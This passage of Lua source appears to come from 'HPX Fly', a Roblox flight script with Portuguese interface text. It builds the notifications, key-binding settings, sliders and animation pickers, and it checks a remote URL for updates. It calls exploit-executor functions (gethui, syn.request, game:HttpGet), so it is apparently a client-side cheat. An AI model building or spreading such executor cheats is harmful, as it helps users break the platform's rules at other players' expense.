			r.AutomaticSize = Enum.AutomaticSize.Y
			r.Position = UDim2.new(0, F, 0, P - 2)
			r.BackgroundTransparency = 1
			r.Parent = f
			local k = Instance.new("UIListLayout")
			k.SortOrder = Enum.SortOrder.LayoutOrder
			k.Padding = UDim.new(0, 3)
			k.Parent = r
			local m = Instance.new("TextLabel")
			m.Size = UDim2.new(1, 0, 0, 16)
			m.LayoutOrder = 1
			m.BackgroundTransparency = 1
			m.Text = C
			m.TextColor3 = Color3.fromRGB(255, 255, 255)
			m.Font = Enum.Font.GothamBold
			m.TextSize = 16
			m.TextXAlignment = Enum.TextXAlignment.Left
			m.TextTruncate = Enum.TextTruncate.AtEnd
			m.Parent = r
			local M = Instance.new("TextLabel")
			M.Size = UDim2.new(1, 0, 0, 0)
			M.AutomaticSize = Enum.AutomaticSize.Y
			M.LayoutOrder = 2
			M.BackgroundTransparency = 1
			M.Text = E or ""
			M.TextColor3 = Color3.fromRGB(255, 255, 255)
			M.Font = Enum.Font.Gotham
			M.TextSize = 13
			M.TextWrapped = true
			M.TextXAlignment = Enum.TextXAlignment.Left
			M.TextYAlignment = Enum.TextYAlignment.Top
			if E and E ~= "" then
				M.Parent = r
			end
			local T = Instance.new("Frame")
			T.Size = UDim2.new(1, 0, 0, 7)
			T.BackgroundTransparency = 1
			T.LayoutOrder = 3
			T.Parent = r
			local a = Instance.new("Frame")
			a.Size = UDim2.new(1, 0, 0, 3)
			a.LayoutOrder = 4
			a.BackgroundColor3 = Color3.fromRGB(54, 54, 60)
			a.BackgroundTransparency = 0.85
			a.BorderSizePixel = 0
			a.Parent = r;
			(Instance.new("UICorner", a)).CornerRadius = UDim.new(1, 0)
			local z = Instance.new("Frame")
			z.Size = UDim2.new(1, 0, 1, 0)
			z.BackgroundColor3 = N
			z.BorderSizePixel = 0
			z.Parent = a;
			(Instance.new("UICorner", z)).CornerRadius = UDim.new(1, 0)
			local S = Instance.new("UIGradient")
			S.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, N),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
			})
			S.Parent = z
			local K = Instance.new("Frame")
			K.Size = UDim2.new(1, 0, 0, D)
			K.LayoutOrder = 5
			K.BackgroundTransparency = 1
			K.Parent = r
			V.Size = UDim2.new(0, 0, 0, 0)
			V.Position = UDim2.new(0, O + B / 2, 0, P + B / 2)
			local b = 26
			if L == "loading" and (Bg.flying and Bg.flying.Parent) then
				b = (b + Bg.flying.AbsoluteSize.Y) + Zg
			end
			FlyController.uiTween(
				f,
				{ Position = UDim2.new(1, -26, 0, b), GroupTransparency = 0 },
				0.42,
				Enum.EasingStyle.Back
			)
			task.delay(0.42, function()
				f:SetAttribute("Entering", nil)
				if L == "flying" then
					FlyController.repositionNotifySlot("loading")
				end
			end)
			task.delay(0.1, function()
				pcall(function()
					FlyController.uiTween(
						V,
						{ Size = UDim2.new(0, B, 0, B), Position = UDim2.new(0, O, 0, P) },
						0.5,
						Enum.EasingStyle.Elastic
					)
				end)
			end)
			if L == "flying" then
				task.spawn(function()
					local C = f.AbsoluteSize.Y
					while f.Parent do
						if f.AbsoluteSize.Y ~= C then
							C = f.AbsoluteSize.Y
							FlyController.repositionNotifySlot("loading")
						end
						RunService.Heartbeat:Wait()
					end
				end)
			end
			task.spawn(function()
				local U = os.clock()
				while f.Parent do
					w.Rotation = ((os.clock() - U) * 40) % 360
					Q.Transparency = 0.3 + 0.25 * (0.5 + 0.5 * math.sin((os.clock() - U) * 3))
					RunService.Heartbeat:Wait()
				end
			end)
			FlyController.uiTween(z, { Size = UDim2.new(0, 0, 1, 0) }, o, Enum.EasingStyle.Linear)
			local I = false
			local function x()
				if I then
					return
				end
				I = true
				if Bg[L] ~= f then
					return
				end
				Bg[L] = nil
				pcall(function()
					FlyController.uiTween(
						f,
						{ Position = f.Position + UDim2.new(0, c + 40, 0, 0), GroupTransparency = 1 },
						0.32,
						Enum.EasingStyle.Quint,
						Enum.EasingDirection.In
					)
				end)
				task.delay(0.38, function()
					pcall(function()
						f:Destroy()
					end)
					if L == "flying" then
						FlyController.repositionNotifySlot("loading")
					end
				end)
			end
			if X then
				pcall(function()
					f.Active = true
					f.InputBegan:Connect(function(U)
						if
							U.UserInputType == Enum.UserInputType.MouseButton1
							or U.UserInputType == Enum.UserInputType.Touch
						then
							pcall(X)
							x()
						end
					end)
				end)
			end
			task.delay(o, x)
		end
		function runtime.parseVersionParts(U)
			local C = {}
			for U in (tostring(U)):gmatch("%d+") do
				table.insert(C, tonumber(U))
			end
			return C
		end
		function runtime.isRemoteVersionNewer(U, C)
			local J, E = runtime.parseVersionParts(U), runtime.parseVersionParts(C)
			local N = math.max(#J, #E)
			for U = 1, N, 1 do
				local C, N = J[U] or 0, E[U] or 0
				if C > N then
					return true
				end
				if C < N then
					return false
				end
			end
			return false
		end
		function runtime.fetchUrl(U)
			local C, J
			C, J = pcall(function()
				return game:HttpGet(U, true)
			end)
			if C and (type(J) == "string" and J ~= "") then
				return J
			end
			C, J = pcall(function()
				return HttpService:GetAsync(U)
			end)
			if C and (type(J) == "string" and J ~= "") then
				return J
			end
			local E = (typeof(request) == "function" and request)
				or (typeof(http_request) == "function" and http_request)
			if E then
				C, J = pcall(function()
					local C = E({ Url = U, Method = "GET" })
					return C and C.Body
				end)
				if C and (type(J) == "string" and J ~= "") then
					return J
				end
			end
			if syn and typeof(syn.request) == "function" then
				C, J = pcall(function()
					local C = syn.request({ Url = U, Method = "GET" })
					return C and C.Body
				end)
				if C and (type(J) == "string" and J ~= "") then
					return J
				end
			end
			return nil
		end
		function runtime.checkForUpdate()
			if runtime.killed then
				return false
			end
			if runtime.updateNoticeShown then
				return true
			end
			local C = runtime.fetchUrl(flightConfig.VERSION_CHECK_URL)
			if type(C) ~= "string" then
				return false
			end
			local J = C:match("%S+")
			if not J or J == "" then
				return false
			end
			if runtime.isRemoteVersionNewer(J, flightConfig.SCRIPT_VERSION) then
				runtime.updateNoticeShown = true
				pcall(function()
					FlyController.notify(
						"HPX Fly",
						"Existe uma versao mais recente. Execute o script novamente para atualizar.",
						Color3.fromRGB(0, 0, 255),
						"error",
						8
					)
				end)
				return true
			end
			return false
		end
		local Fg = Color3.fromRGB(255, 255, 255)
		local vg = Color3.fromRGB(4, 4, 4)
		local hg = Color3.fromRGB(200, 200, 200)
		local Wg = Color3.fromRGB(255, 255, 255)
		local cg = Color3.fromRGB(255, 255, 255)
		local fg = Color3.fromRGB(255, 255, 255)
		local dg = Color3.fromRGB(255, 255, 255)
		local yg = Color3.fromRGB(0, 0, 255)
		local wg = Color3.fromRGB(255, 255, 255)
		local Yg = hg
		local Vg
		local Qg
		local rg
		function FlyController._buildSettingsUI()
			rg = {
				open = false,
				capturing = nil,
				inputLockUntil = 0,
				container = nil,
				card = nil,
				buttons = {},
			}

			local o = 0.2
			local X
			local function H()
				if X and X.Parent then
					X.Enabled = true
					return X
				end
				local U = Instance.new("ScreenGui")
				U.Name = "IFlyMenu"
				U.DisplayOrder = 100
				U.Enabled = true
				U.ResetOnSpawn = false
				U.IgnoreGuiInset = true
				U.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
				local parented = false
				if type(gethui) == "function" then
					parented = pcall(function()
						U.Parent = gethui()
						assert(U.Parent, "GUI parent unavailable")
					end)
				end
				if not parented then
					parented = pcall(function()
						local playerGui = localPlayer:FindFirstChildOfClass("PlayerGui")
							or localPlayer:WaitForChild("PlayerGui", 10)
						assert(playerGui, "PlayerGui unavailable")
						U.Parent = playerGui
						assert(U.Parent == playerGui, "PlayerGui rejected the menu")
					end)
				end
				if not parented then
					parented = pcall(function()
						local coreGui = game:GetService("CoreGui")
						U.Parent = coreGui
						assert(U.Parent == coreGui, "CoreGui rejected the menu")
					end)
				end
				if not parented then
					U:Destroy()
					error("[Hpxfly] Nao foi possivel criar o painel no PlayerGui ou CoreGui")
				end
				X = U
				return U
			end
			local function O(C)
				local J = C.Size
				FlyController.uiTween(C, { Size = J - UDim2.new(0, 6, 0, 4) }, 0.07, Enum.EasingStyle.Quad)
				task.delay(0.08, function()
					pcall(function()
						FlyController.uiTween(C, { Size = J }, 0.25, Enum.EasingStyle.Back)
					end)
				end)
			end
			local function P()
				rg.capturing = nil
				rg.inputLockUntil = os.clock() + o
			end
			local function D(C, N, A)
				if rg.capturing then
					return
				end
				rg.capturing = C
				A = A or N:FindFirstChildOfClass("UIStroke")
				N.Text = "pressione uma tecla"
				FlyController.uiTween(
					N,
					{ BackgroundColor3 = hg, BackgroundTransparency = 0.55 },
					0.2,
					Enum.EasingStyle.Sine
				)
				if A then
					A.Color = hg
				end
				task.spawn(function()
					if A then A.Transparency = 0.1 end
					while rg.capturing == C and N.Parent do
						task.wait(0.1)
					end
					if A then
						A.Color = hg
						A.Transparency = 0.5
					end
					pcall(function()
						FlyController.uiTween(
							N,
							{ BackgroundColor3 = vg, BackgroundTransparency = 0.08 },
							0.25,
							Enum.EasingStyle.Sine
						)
					end)
				end)
				local function o()
					N.Text = FlyController.prettyKeyName(flightConfig[C.cfg])
					P()
				end
				local t
				t = UserInputService.InputBegan:Connect(function(J)
					if J.UserInputType ~= Enum.UserInputType.Keyboard then
						return
					end
					local E = J.KeyCode
					if FlyController.isShiftKeyName(E.Name) then
						N.Text = "Shift reservado ao Roblox"
						return
					end
					t:Disconnect()
					if E == Enum.KeyCode.Escape or E == Enum.KeyCode.Unknown then
						o()
						return
					end
					for C, J in ipairs(i) do
						if flightConfig[J] == E then
							FlyController.notify(
								"Tecla em uso",
								FlyController.prettyKeyName(E) .. " ja esta sendo usada para movimento",
								yg,
								"error",
								2.5
							)
							o()
							return
						end
					end
					local A = nil
					for U, J in ipairs(n) do
						if J.id ~= C.id and flightConfig[J.cfg] == E then
							A = J
							break
						end
					end
					local L = flightConfig[C.cfg]
					local nextFlyKey = flightConfig.KEY_TOGGLE
					if C.id == "fly" then
						nextFlyKey = E
					elseif A and A.id == "fly" then
						nextFlyKey = L
					end
					if nextFlyKey and runtime.canUsePanelFlyKey and not runtime.canUsePanelFlyKey(nextFlyKey) then
						FlyController.notify("Tecla em uso", "Essa tecla ja esta reservada no painel HPX", yg, "error", 2.5)
						o()
						return
					end
					flightConfig[C.cfg] = E
					savedSettings.binds[C.id] = E.Name
					if A then
						flightConfig[A.cfg] = L
						savedSettings.binds[A.id] = L.Name
						local C = rg.buttons[A.id]
						if C then
							C.Text = FlyController.prettyKeyName(L)
						end
					end
					if runtime.syncPanelFlyKey then
						runtime.syncPanelFlyKey()
					end
					FlyController.saveSettings(savedSettings)
					N.Text = FlyController.prettyKeyName(E)
					P()
					O(N)
					e()
					if A then
						FlyController.notify(
							"Teclas trocadas",
							C.label
								.. (
									" \226\134\146 "
									.. (
										FlyController.prettyKeyName(E)
										.. (
											"  |  "
											.. (A.label .. (" \226\134\146 " .. FlyController.prettyKeyName(L)))
										)
									)
								),
							wg,
							"success",
							3
						)
					else
						FlyController.notify(
							"Tecla salva",
							C.label .. ("  \226\134\146  " .. FlyController.prettyKeyName(E)),
							wg,
							"success",
							2
						)
					end
				end)
			end
			local function w(C, J, E)
				local N = Instance.new("Frame")
				N.Size = UDim2.new(0, 44, 0, 24)
				N.BackgroundColor3 = J and hg or Color3.fromRGB(57, 57, 57)
				N.BackgroundTransparency = 0.25
				N.ClipsDescendants = true
				N.Active = true
				N.Parent = C;
				(Instance.new("UICorner", N)).CornerRadius = UDim.new(1, 0)
				local A = Instance.new("UIStroke")
				A.Color = hg
				A.Transparency = 0.6
				A.Thickness = 1
				A.Parent = N
				local o = Instance.new("Frame")
				o.Size = UDim2.new(0, 18, 0, 18)
				o.Position = J and UDim2.new(1, -21, 0.5, -9) or UDim2.new(0, 3, 0.5, -9)
				o.BackgroundColor3 = Color3.new(1, 1, 1)
				o.Parent = N;
				(Instance.new("UICorner", o)).CornerRadius = UDim.new(1, 0)
				local t = Instance.new("UIStroke")
				t.Color = Color3.fromRGB(0, 0, 0)
				t.Transparency = 0.85
				t.Thickness = 1
				t.Parent = o
				local L = J
				N.InputBegan:Connect(function(C)
					if
						C.UserInputType == Enum.UserInputType.MouseButton1
						or C.UserInputType == Enum.UserInputType.Touch
					then
						L = not L
						local C = L and hg or Color3.fromRGB(57, 57, 57)
						local J = L and UDim2.new(1, -21, 0.5, -9) or UDim2.new(0, 3, 0.5, -9)
						FlyController.uiTween(N, { BackgroundColor3 = C }, 0.25, Enum.EasingStyle.Sine)
						FlyController.uiTween(o, { Position = J }, 0.25, Enum.EasingStyle.Back)
						E(L)
					end
				end)
				return {
					set = function(C)
						if L == C then
							return
						end
						L = C
						local J = L and hg or Color3.fromRGB(57, 57, 57)
						local E = L and UDim2.new(1, -21, 0.5, -9) or UDim2.new(0, 3, 0.5, -9)
						FlyController.uiTween(N, { BackgroundColor3 = J }, 0.25, Enum.EasingStyle.Sine)
						FlyController.uiTween(o, { Position = E }, 0.25, Enum.EasingStyle.Back)
					end,
				}
			end
			function runtime.wireSlider(U, C, J)
				local N = Instance.new("TextButton")
				N.Name = "SliderHitbox"
				N.Text = ""
				N.AutoButtonColor = false
				N.BackgroundTransparency = 1
				N.AnchorPoint = Vector2.new(0, 0.5)
				N.Size = UDim2.new(1, 16, 0, 30)
				N.Position = UDim2.new(0, -8, 0.5, 0)
				N.ZIndex = U.ZIndex + 5
				N.Parent = U
				local A, o, t = nil, nil, true
				local function L()
					if not A then
						return
					end
					A = nil
					if o then
						pcall(function()
							o.ScrollingEnabled = t
						end)
					end
					o = nil
					if J then
						pcall(J)
					end
				end
				N.InputBegan:Connect(function(J)
					local E = J.UserInputType
					if E ~= Enum.UserInputType.MouseButton1 and E ~= Enum.UserInputType.Touch then
						return
					end
					if A then
						return
					end
					A = J
					o = U:FindFirstAncestorOfClass("ScrollingFrame")
					if o then
						t = o.ScrollingEnabled
						o.ScrollingEnabled = false
					end
					C(J.Position.X)
				end)
				local X = UserInputService.InputChanged:Connect(function(U)
					if not A then
						return
					end
					if A.UserInputType == Enum.UserInputType.Touch then
						if U ~= A then
							return
						end
					elseif U.UserInputType ~= Enum.UserInputType.MouseMovement then
						return
					end
					C(U.Position.X)
				end)
				local l = UserInputService.InputEnded:Connect(function(U)
					if not A then
						return
					end
					if
						U == A
						or (
							A.UserInputType == Enum.UserInputType.MouseButton1
								and U.UserInputType == Enum.UserInputType.MouseButton1
						)
					then
						L()
					end
				end)
				N.Destroying:Connect(function()
					X:Disconnect()
					l:Disconnect()
				end)
			end
			local function Q(C, J, E, N, A, o, t, L)
				local X = Instance.new("Frame")
				X.Size = UDim2.new(1, 0, 0, 58)
				X.BackgroundColor3 = Fg
				X.BackgroundTransparency = 0.9
				X.BorderSizePixel = 0
				X.LayoutOrder = J
				X.Parent = C;
				(Instance.new("UICorner", X)).CornerRadius = UDim.new(0, 13)
				local H = Instance.new("UIStroke", X)
				H.Color = Color3.new(1, 1, 1)
				H.Transparency = 0.86
				H.Thickness = 1
				X.MouseEnter:Connect(function()
					FlyController.uiTween(X, { BackgroundTransparency = 0.8 }, 0.15, Enum.EasingStyle.Sine)
					FlyController.uiTween(H, { Transparency = 0.62 }, 0.15, Enum.EasingStyle.Sine)
				end)
				X.MouseLeave:Connect(function()
					FlyController.uiTween(X, { BackgroundTransparency = 0.9 }, 0.2, Enum.EasingStyle.Sine)
					FlyController.uiTween(H, { Transparency = 0.86 }, 0.2, Enum.EasingStyle.Sine)
				end)
				local e = Instance.new("TextLabel", X)
				e.Size = UDim2.new(0.6, 0, 0, 20)
				e.Position = UDim2.new(0, 14, 0, 6)
				e.BackgroundTransparency = 1
				e.Text = E
				e.TextColor3 = cg
				e.TextSize = 12
					e.TextWrapped = true
					e.TextScaled = true
					Instance.new("UITextSizeConstraint", e).MaxTextSize = e.TextSize
				e.Font = Enum.Font.GothamMedium
				e.TextXAlignment = Enum.TextXAlignment.Left
				local O = Instance.new("TextLabel", X)
				O.Size = UDim2.new(0.38, -16, 0, 20)
				O.Position = UDim2.new(0.62, 0, 0, 6)
				O.BackgroundTransparency = 1
				O.TextColor3 = Color3.fromRGB(255, 255, 255)
				O.TextSize = 12
				O.Font = Enum.Font.GothamBold
				O.TextXAlignment = Enum.TextXAlignment.Right
				local function P(U)
					return o and string.format("%.1f", U)
						or ("x" .. string.format(U >= 100 and "%.0f" or "%.2f", U))
				end
				O.Text = P(N())
				local u = Instance.new("Frame", X)
				u.Size = UDim2.new(1, -28, 0, 6)
				u.Position = UDim2.new(0, 14, 0, 38)
				u.BackgroundColor3 = Color3.new(1, 1, 1)
				u.BackgroundTransparency = 0.88
				u.BorderSizePixel = 0
				(Instance.new("UICorner", u)).CornerRadius = UDim.new(1, 0)
				local D = Instance.new("Frame", u)
				D.Name = "Fill"
				D.BackgroundColor3 = hg
				D.BorderSizePixel = 0
				(Instance.new("UICorner", D)).CornerRadius = UDim.new(1, 0)
				local B = Instance.new("Frame", u)
				B.Size = UDim2.new(0, 14, 0, 14)
				B.AnchorPoint = Vector2.new(0.5, 0.5)
				B.BackgroundColor3 = Color3.new(1, 1, 1)
				B.BorderSizePixel = 0
				B.ZIndex = 2
				(Instance.new("UICorner", B)).CornerRadius = UDim.new(1, 0)
				local Z = Instance.new("UIStroke", B)
				Z.Color = hg
				Z.Thickness = 1.5
				local function F(C, J)
					C = math.max(C, o and t or 0.01)
					A(C)
					O.Text = P(C)
					local E = math.clamp((C - t) / (L - t), 0, 1)
					FlyController.uiTween(D, { Size = UDim2.new(E, 0, 1, 0) }, 0.1, Enum.EasingStyle.Sine)
					B.Position = UDim2.new(E, 0, 0.5, 0)
					if not J then
						FlyController.persistSettings()
					end
				end
				do
					local U = math.clamp((N() - t) / (L - t), 0, 1)
					D.Size = UDim2.new(U, 0, 1, 0)
					B.Position = UDim2.new(U, 0, 0.5, 0)
				end
				local function v(U)
					local C = u.AbsoluteSize.X
					local J = u.AbsolutePosition.X
					local E = math.clamp(U - J, 0, C)
					local N = E / math.max(C, 1)
					F(t + (L - t) * N, true)
				end
				runtime.wireSlider(u, v, FlyController.persistSettings)
				return { container = X, fill = D, valueLabel = O, apply = F }
			end
			local function b(C, E)

				local e = Instance.new("Frame")
				e.Size = UDim2.new(1, 0, 1, 0)
				e.BackgroundTransparency = 1
				e.Visible = false
				e.Parent = C
				local P = Instance.new("Frame")
				P.Size = UDim2.new(1, 0, 0, 26)
				P.BackgroundTransparency = 1
				P.Parent = e
				local u = Instance.new("TextLabel")
				u.Size = UDim2.new(1, -70, 1, 0)
				u.Position = UDim2.new(0, 2, 0, 0)
				u.BackgroundTransparency = 1
				u.Text = E.headerText
				u.TextColor3 = dg
				u.TextSize = 10
				u.Font = Enum.Font.GothamBold
				u.TextXAlignment = Enum.TextXAlignment.Left
				u.Parent = P
				local D = Instance.new("Frame")
				D.Size = UDim2.new(0, 40, 0, 18)
				D.Position = UDim2.new(1, -44, 0.5, -9)
				D.BackgroundColor3 = Fg
				D.BackgroundTransparency = 0.72
				D.Parent = P;
				(Instance.new("UICorner", D)).CornerRadius = UDim.new(1, 0)
				local B = Instance.new("UIStroke", D)
				B.Color = Color3.new(1, 1, 1)
				B.Transparency = 0.75
				B.Thickness = 1
				local Z = Instance.new("TextLabel", D)
				Z.Size = UDim2.new(1, 0, 1, 0)
				Z.BackgroundTransparency = 1
				local F = {}
				local v = 0
				if E.groups then
					for U, C in ipairs(E.groups) do
						table.insert(F, { isHeader = true, label = C.label })
						for U, C in ipairs(C.names) do
							table.insert(F, { isHeader = false, name = C })
							v = v + 1
						end
					end
				else
					for U, C in ipairs(E.order) do
						table.insert(F, { isHeader = false, name = C })
						v = v + 1
					end
				end
				Z.Text = tostring(v)
				Z.TextColor3 = fg
				Z.TextSize = 10
				Z.Font = Enum.Font.GothamBold
				local q = 0
				local h = nil
				if E.searchable then
					q = 34
					local U = Instance.new("Frame")
					U.Size = UDim2.new(1, 0, 0, 30)
					U.Position = UDim2.new(0, 0, 0, 28)
					U.BackgroundColor3 = Fg
					U.BackgroundTransparency = 0.86
					U.Parent = e;
					(Instance.new("UICorner", U)).CornerRadius = UDim.new(0, 10)
					local C = Instance.new("UIStroke", U)
					C.Color = Color3.new(1, 1, 1)
					C.Transparency = 0.8
					C.Thickness = 1
					local J = Instance.new("Frame")
					J.Size = UDim2.new(0, 11, 0, 11)
					J.Position = UDim2.new(0, 10, 0.5, -8)
					J.BackgroundTransparency = 1
					J.Parent = U;
					(Instance.new("UICorner", J)).CornerRadius = UDim.new(1, 0)
					local E = Instance.new("UIStroke", J)
					E.Color = dg
					E.Thickness = 1.5
					local N = Instance.new("Frame")
					N.Size = UDim2.new(0, 6, 0, 1.5)
					N.Position = UDim2.new(0, 18, 0.5, 2)
					N.Rotation = 45
					N.BackgroundColor3 = dg
					N.BorderSizePixel = 0
					N.Parent = U
					h = Instance.new("TextBox")
					h.Size = UDim2.new(1, -34, 1, 0)
					h.Position = UDim2.new(0, 28, 0, 0)
					h.BackgroundTransparency = 1
					h.Text = ""
					h.PlaceholderText = "Buscar poses\226\128\166"
					h.PlaceholderColor3 = dg
					h.TextColor3 = cg
					h.Font = Enum.Font.GothamMedium
					h.TextSize = 12
					h.TextXAlignment = Enum.TextXAlignment.Left
					h.ClearTextOnFocus = false
					h.Parent = U
				end
				local W = Instance.new("ScrollingFrame")
				W.Name = "AnimationScroller"
				W.Size = UDim2.new(1, 0, 1, -(30 + q))
				W.Position = UDim2.new(0, 0, 0, 30 + q)
				W.BackgroundTransparency = 1
				W.ScrollBarThickness = 4
				W.ScrollingDirection = Enum.ScrollingDirection.Y
				W.VerticalScrollBarInset = Enum.ScrollBarInset.Always
				W.ScrollBarImageColor3 = hg
				W.ScrollBarImageTransparency = 0.35
				W.CanvasSize = UDim2.new(0, 0, 0, 0)
				W.AutomaticCanvasSize = Enum.AutomaticSize.Y
				W.Parent = e
				local c = Instance.new("UIListLayout")
				c.Padding = UDim.new(0, 5)
				c.SortOrder = Enum.SortOrder.LayoutOrder
				c.Parent = W
				local f = Instance.new("UIPadding")
				f.PaddingRight = UDim.new(0, 9)
				f.PaddingTop = UDim.new(0, 2)
				f.PaddingBottom = UDim.new(0, 6)
				f.Parent = W
				local d = {}
				local function w()
					local selected = E.getCurrent()
					for name, row in pairs(d) do
						local active = name == selected
						if row.selected ~= active then
							row.selected = active
							row.button.BackgroundTransparency = active and 0 or 0.9
							row.label.TextColor3 = active and vg or Fg
							row.label.Font = active and Enum.Font.GothamBold or Enum.Font.GothamMedium
							row.mark.Visible = active
						end
					end
				end
				local Y = {}
				local V = nil
				for C, J in ipairs(F) do
					if J.isHeader then
						local U = Instance.new("Frame")
						U.Size = UDim2.new(1, 0, 0, 22)
						U.BackgroundTransparency = 1
						U.LayoutOrder = C
						U.Parent = W
						local E = Instance.new("Frame")
						E.Size = UDim2.new(0, 3, 0, 11)
						E.Position = UDim2.new(0, 2, 0.5, -5)
						E.BackgroundColor3 = hg
						E.BorderSizePixel = 0
						E.Parent = U;
						(Instance.new("UICorner", E)).CornerRadius = UDim.new(1, 0)
						local N = Instance.new("TextLabel")
						N.Size = UDim2.new(1, -16, 1, 0)
						N.Position = UDim2.new(0, 12, 0, 0)
						N.BackgroundTransparency = 1
						N.Text = J.label
						N.TextColor3 = dg
						N.TextSize = 10
						N.Font = Enum.Font.GothamBold
						N.TextXAlignment = Enum.TextXAlignment.Left
						N.Parent = U
						V = { frame = U, names = {} }
						table.insert(Y, V)
					else
						local o = J.name
						if V then
							table.insert(V.names, o)
						end
						local t = E.displayNames[o] or o
						local L = Instance.new("TextButton")
						L.Name = o
						L.Size = UDim2.new(1, 0, 0, 38)
						L.BackgroundColor3 = Fg
						L.BackgroundTransparency = 0.9
						L.Text = ""
						L.AutoButtonColor = true
						L.ClipsDescendants = false
						L.LayoutOrder = C
						L.Parent = W;
						(Instance.new("UICorner", L)).CornerRadius = UDim.new(0, 13)

						local F = Instance.new("TextLabel")
						F.Size = UDim2.new(1, -42, 1, 0)
						F.Position = UDim2.new(0, 12, 0, 0)
						F.BackgroundTransparency = 1
						F.Text = t
						F.TextColor3 = cg
						F.TextSize = 14
						F.TextScaled = true
						F.TextWrapped = true
						F.Font = Enum.Font.GothamMedium
						F.TextXAlignment = Enum.TextXAlignment.Left
						F.TextTruncate = Enum.TextTruncate.None
						local labelSizeConstraint = Instance.new("UITextSizeConstraint")
						labelSizeConstraint.MinTextSize = 10
						labelSizeConstraint.MaxTextSize = 15
						labelSizeConstraint.Parent = F
						F.ZIndex = 4
						F.Parent = L
						local mark = Instance.new("Frame")
						mark.Name = "Selecionada"
						mark.Size = UDim2.fromOffset(8, 8)
						mark.Position = UDim2.new(1, -21, 0.5, -4)
						mark.BackgroundColor3 = vg
						mark.BorderSizePixel = 0
						mark.Parent = L
						Instance.new("UICorner", mark).CornerRadius = UDim.new(0.5, 0)
						d[o] = { button = L, label = F, mark = mark }
						L.Activated:Connect(function()
							E.onSelect(o, w)
						end)
					end
				end
				w()
				if h then
					local function U()
						local U = ((h.Text:lower()):gsub("^%s+", "")):gsub("%s+$", "")
						for C, J in ipairs(Y) do
							local N = (U == "")
							for C, J in ipairs(J.names) do
								local A = d[J]
								if A then
									local C = ((E.displayNames[J] or J)):lower()
									local o = U == "" or C:find(U, 1, true) ~= nil
									A.button.Visible = o
									if o then
										N = true
									end
								end
							end
							J.frame.Visible = N
						end
					end
					(h:GetPropertyChangedSignal("Text")):Connect(U)
				end
				return e, w
			end
			local function I(C)
				local J, E = b(C, {
					groups = B,
					searchable = true,
					displayNames = Z,
					headerText = "ESCOLHA SUA POSE",
					getCurrent = function()
						return R
					end,

					onSelect = function(C, J)
						if R == C then
							return
						end
						local E = idleAnimations[C]
						if E then
							FlyController.cacheAnimationId(E.AnimationId)
						end
						R = C
						FlyController.updateGear5Aura()
						FlyController.persistSettings()
						if flightState.flying and runtime.LEGACY_FORMAT_IDLES[C] then
							flightState.idlePendingRefly = true
							J()
							FlyController.notify(
								"Animacao na fila",
								"Esta animacao usa um formato antigo. Pouse e decole novamente, ou alterne o voo, para ela funcionar.",
								wg,
								"info",
								4
							)
							return
						end
						flightState.idlePendingRefly = false
						J()
						if flightState.flying and runtime.SLOW_REPLICATION_IDLES[C] then
							FlyController.notify(
								"Atencao",
								"Esta animacao pode parecer lenta para outros jogadores no inicio, mas funciona normalmente quando terminar de carregar.",
								hg,
								"info",
								4
							)
						end
						if flightState.flying then
							runtime.suppressBlockDefaultAnimsUntil = os.clock() + 0.3
							FlyController.hardResetIdlePlayback()
							FlyController.playCurrentIdle()
						end
					end,
				})
				j = J:FindFirstChild("AnimationScroller")
				rg.refreshIdlesList = E
				return J
			end
			local function x(C)
				local J = Instance.new("Frame")
				J.Size = UDim2.new(1, 0, 1, 0)
				J.BackgroundTransparency = 1
				J.Visible = false
				J.Parent = C
				local E = Instance.new("Frame")
				E.Size = UDim2.new(1, 0, 0, 28)
				E.BackgroundColor3 = Fg
				E.BackgroundTransparency = 0.9
				E.Parent = J;
				(Instance.new("UICorner", E)).CornerRadius = UDim.new(0, 8)
				local N = Instance.new("TextLabel")
				N.Size = UDim2.new(1, -56, 1, 0)
				N.Position = UDim2.new(0, 10, 0, 0)
				N.BackgroundTransparency = 1
				N.Text = "Animação de Decolagem"
				N.TextColor3 = fg
				N.TextSize = 11
					N.TextWrapped = true
					N.TextScaled = true
					Instance.new("UITextSizeConstraint", N).MaxTextSize = N.TextSize
				N.Font = Enum.Font.GothamSemibold
				N.TextXAlignment = Enum.TextXAlignment.Left
				N.Parent = E
				local A = Instance.new("Frame")
				A.Size = UDim2.new(0, 36, 0, 18)
				A.Position = UDim2.new(1, -46, 0.5, -9)
				A.BackgroundColor3 = flightState.takeoffsEnabled and hg or Fg
				A.BackgroundTransparency = flightState.takeoffsEnabled and 0.2 or 0.8
				A.Parent = E;
				(Instance.new("UICorner", A)).CornerRadius = UDim.new(1, 0)
				local o = Instance.new("Frame")
				o.Size = UDim2.new(0, 14, 0, 14)
				o.Position = flightState.takeoffsEnabled and UDim2.new(1, -16, 0.5, -7)
					or UDim2.new(0, 2, 0.5, -7)
				o.BackgroundColor3 = Color3.new(1, 1, 1)
				o.Parent = A;
				(Instance.new("UICorner", o)).CornerRadius = UDim.new(1, 0)
				local t = Instance.new("TextButton")
				t.Size = UDim2.new(1, 0, 1, 0)
				t.BackgroundTransparency = 1
				t.Text = ""
				t.Parent = A
				local function L(C)
					FlyController.uiTween(
						A,
						{ BackgroundColor3 = C and hg or Fg, BackgroundTransparency = C and 0.2 or 0.8 },
						0.15,
						Enum.EasingStyle.Sine
					)
					FlyController.uiTween(
						o,
						{ Position = C and UDim2.new(1, -16, 0.5, -7) or UDim2.new(0, 2, 0.5, -7) },
						0.15,
						Enum.EasingStyle.Sine
					)
				end
				rg.takeoffTabSwitch = L
				t.MouseButton1Click:Connect(function()
					flightState.takeoffsEnabled = not flightState.takeoffsEnabled
					FlyController.persistSettings()
					L(flightState.takeoffsEnabled)
					if rg.takeoffToggleHandle then
						rg.takeoffToggleHandle.set(flightState.takeoffsEnabled)
					end
				end)
				local X = Instance.new("Frame")
				X.Size = UDim2.new(1, 0, 1, -34)
				X.Position = UDim2.new(0, 0, 0, 34)
				X.BackgroundTransparency = 1
				X.Parent = J
				local l = b(X, {
					order = v,
					displayNames = q,
					headerText = "ESCOLHA A DECOLAGEM",
					getCurrent = function()
						return s
					end,
					onSelect = function(C, J)
						if s == C then
							return
						end
						local E = F[C]
						if E then
							FlyController.cacheAnimationId(E.AnimationId)
						end
						s = C
						FlyController.persistSettings()
						J()
						FlyController.notify("Decolagem selecionada", q[C] or C, hg, "success", 1.5)
					end,
				})
				l.Visible = true
				return J
			end
			local function g(C, J)
				local N = Instance.new("Frame")
